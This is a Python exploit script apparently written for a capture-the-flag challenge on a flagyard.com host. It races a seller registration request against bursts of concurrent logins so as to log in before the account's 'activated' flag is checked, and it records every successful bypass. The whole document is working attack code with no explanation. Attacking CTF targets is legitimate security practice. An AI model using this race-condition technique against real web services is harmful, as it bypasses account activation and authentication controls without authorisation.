import requests, json, threading, random, string

BASE = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

def rand_name():
    return "rc2_" + ''.join(random.choices(string.ascii_lowercase, k=8))

hits = []
lock = threading.Lock()

def worker():
    uname = rand_name()
    body = json.dumps({"username": uname, "password": "p", "bio": "b", "activated": False})
    def do_login():
        try:
            r = requests.post(f"{BASE}/login/seller", json={"username": uname, "password": "p"}, timeout=8)
            if "not activated" not in r.text and "Check your credentials" not in r.text:
                with lock:
                    hits.append((uname, r.status_code, r.text[:150]))
        except Exception:
            pass
    # fire registration and a burst of logins nearly simultaneously
    reg_thread = threading.Thread(target=lambda: requests.post(f"{BASE}/register/seller", data=body, headers={"Content-Type":"application/json"}, timeout=8))
    login_threads = [threading.Thread(target=do_login) for _ in range(6)]
    reg_thread.start()
    for lt in login_threads:
        lt.start()
    reg_thread.join()
    for lt in login_threads:
        lt.join()

threads = [threading.Thread(target=worker) for _ in range(25)]
for t in threads: t.start()
for t in threads: t.join()

print("hits:", len(hits))
for h in hits:
    print(h)
print("done")
